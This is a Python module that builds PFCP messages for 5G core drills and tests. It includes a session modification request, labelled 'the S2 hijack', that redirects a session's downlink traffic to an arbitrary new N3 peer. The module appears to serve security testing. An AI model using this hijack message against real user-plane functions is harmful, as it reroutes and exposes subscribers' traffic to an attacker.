"""Build PFCP messages (TS 29.244) for drills and tests: establishment request/response and a
modification request whose Update FAR points the downlink at a new N3 peer (the S2 hijack)."""
from __future__ import annotations

import ipaddress
import struct


def ie(t: int, v: bytes) -> bytes:
    return struct.pack(">HH", t, len(v)) + v


def header(mtype: int, seid: int | None, seq: int, body: bytes) -> bytes:
    flags = 0x20 | (0x01 if seid is not None else 0)
    rest = (struct.pack(">Q", seid) if seid is not None else b"") + seq.to_bytes(3, "big") + b"\x00" + body
    return struct.pack(">BBH", flags, mtype, len(rest)) + rest


def f_seid(seid: int, ip: str) -> bytes:
    return ie(57, b"\x02" + struct.pack(">Q", seid) + ipaddress.IPv4Address(ip).packed)


def establishment_request(seq: int, cp_seid: int, smf_ip: str, ue_ip: str) -> bytes:
    pdi = ie(2, ie(20, b"\x01") + ie(93, b"\x02" + ipaddress.IPv4Address(ue_ip).packed))   # source iface + UE IP
    pdr = ie(1, ie(56, b"\x00\x01") + ie(29, b"\x00\x00\x00\xff") + pdi)
    far = ie(3, ie(108, b"\x00\x00\x00\x01") + ie(44, b"\x02\x00"))                         # FAR id, apply action FORW
    return header(50, 0, seq, ie(60, b"\x00" + ipaddress.IPv4Address(smf_ip).packed) + f_seid(cp_seid, smf_ip) + pdr + far)


def establishment_response(seq: int, cp_seid: int, up_seid: int, upf_ip: str) -> bytes:
    return header(51, cp_seid, seq, ie(60, b"\x00" + ipaddress.IPv4Address(upf_ip).packed) + ie(19, b"\x01")
                  + f_seid(up_seid, upf_ip))


def modification_request(seq: int, up_seid: int, new_peer: str, teid: int = 0x1234) -> bytes:
    ohc = ie(84, b"\x01\x00" + struct.pack(">I", teid) + ipaddress.IPv4Address(new_peer).packed)   # GTP-U/UDP/IPv4
    upd_fp = ie(11, ie(42, b"\x00") + ohc)                                                         # dest iface access
    upd_far = ie(10, ie(108, b"\x00\x00\x00\x01") + ie(44, b"\x02\x00") + upd_fp)
    return header(52, up_seid, seq, upd_far)
